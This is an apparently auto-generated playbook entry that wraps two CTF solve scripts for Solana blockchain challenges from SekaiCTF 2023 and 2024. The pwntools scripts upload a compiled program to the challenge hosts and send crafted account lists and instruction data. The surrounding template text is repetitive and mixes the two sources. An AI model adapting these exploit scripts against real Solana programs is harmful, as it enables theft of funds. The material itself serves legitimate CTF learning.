# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A6CFCDE4AF3AD006`
> Repository: project-sekai-ctf/sekaictf-2023
> Original path: misc/play-for-free/solution/solve.py
> Source: https://github.com/project-sekai-ctf/sekaictf-2023/blob/4dc0f1fb2836c64b3a502e2538ba32530996b8c9/misc/play-for-free/solution/solve.py
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Sekaictf 2023
**Difficulty:** 

## Description

The account order is important for Solang https://solang.readthedocs.io/en/latest/targets/solana.html#solana-account-management

## Concept

The account order is important for Solang https://solang.readthedocs.io/en/latest/targets/solana.html#solana-account-management

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

The account order is important for Solang https://solang.readthedocs.io/en/latest/targets/solana.html#solana-account-management

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
import pwn
from hashlib import sha256
from base58 import b58decode
from solders.system_program import ID

# The account order is important for Solang
# https://solang.readthedocs.io/en/latest/targets/solana.html#solana-account-management
account_metas = [
    ("user data", "sw"),
    ("user", "sw"),
    ("data account", "-w"),
    ("program", "-r"),
    ("system program", "-r"),
]

HOST = "chals.sekai.team"
PORT = 5043
p = pwn.remote(HOST, PORT)

with open("Solve.so", "rb") as f:
    solve = f.read()

p.sendlineafter(b"program pubkey: \n", b"So1bCJvDc3p3PoqbVB33h4qyHrPzikCeDfQ5kpAmjV6")
p.sendlineafter(b"program len: \n", str(len(solve)).encode())
p.send(solve)

accounts = {}
for l in p.recvuntil(b"num accounts: \n", drop=True).strip().split(b"\n"):
    [name, pubkey] = l.decode().split(": ")
    accounts[name] = pubkey

accounts["system program"] = ID
instruction_data = sha256(b'global:new').digest()[:8] + b58decode(accounts["program"])

p.sendline(str(len(account_metas)).encode())
for (name, perms) in account_metas:
    p.sendline(f"{perms} {accounts[name]}".encode())
p.sendlineafter(b"ix len: \n", str(len(instruction_data)).encode())
p.send(instruction_data)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
import pwn
import codecs
from hashlib import sha256
from base58 import b58decode
from solders.pubkey import Pubkey
from solders.system_program import ID
from solders.sysvar import CLOCK

# The account order is important for Solang
# https://solang.readthedocs.io/en/latest/targets/solana.html#solana-account-management
account_metas = [
    ("user data", "sw"),
    ("user", "sw"),
    ("data account", "-w"),
    ("live bonus", "-w"),
    ("event info", "-w"),
    ("system", "-r"),
    ("clock", "-r"),
    ("program", "-r"),
]

HOST = "ibennto.chals.sekai.team"
PORT = 1337
p = pwn.remote(HOST, PORT, ssl=True)

with open("Solve.so", "rb") as f:
    solve = f.read()

p.sendlineafter(b"program pubkey: \n", b"So1bCJvDc3p3PoqbVB33h4qyHrPzikCeDfQ5kpAmjV6")
p.sendlineafter(b"program len: \n", str(len(solve)).encode())
p.send(solve)

accounts = {}
for l in p.recvuntil(b"num accounts: \n", drop=True).strip().split(b"\n"):
    [name, pubkey] = l.decode().split(": ")
    accounts[name] = pubkey

accounts["system"] = ID
accounts["clock"] = CLOCK
program_id = Pubkey.from_string(accounts["program"])
convert = lambda x: bytes.fromhex(codecs.encode(x, "hex").decode())
accounts["live bonus"] = Pubkey.find_program_address(
    [convert(b"LiveBonus"), b58decode(accounts["user"])], program_id
)[0]
accounts["event info"] = Pubkey.find_program_address(
    [convert(b"EventInfo"), b58decode(accounts["user"])], program_id
)[0]
instruction_data = sha256(b"global:new").digest()[:8] + b58decode(accounts["program"])

p.sendline(str(len(account_metas)).encode())
for name, perms in account_metas:
    p.sendline(f"{perms} {accounts[name]}".encode())
p.sendlineafter(b"ix len: \n", str(len(instruction_data)).encode())
p.send(instruction_data)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `project-sekai-ctf/sekaictf-2023`
- Path: `misc/play-for-free/solution/solve.py`
- Commit: `4dc0f1fb2836c64b3a502e2538ba32530996b8c9`
- URL: https://github.com/project-sekai-ctf/sekaictf-2023/blob/4dc0f1fb2836c64b3a502e2538ba32530996b8c9/misc/play-for-free/solution/solve.py
- Source: https://github.com/project-sekai-ctf/sekaictf-2024/blob/e7c9183860a846dd2c4e0d1fd5d5a1fe468e1244/blockchains/ibennto/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
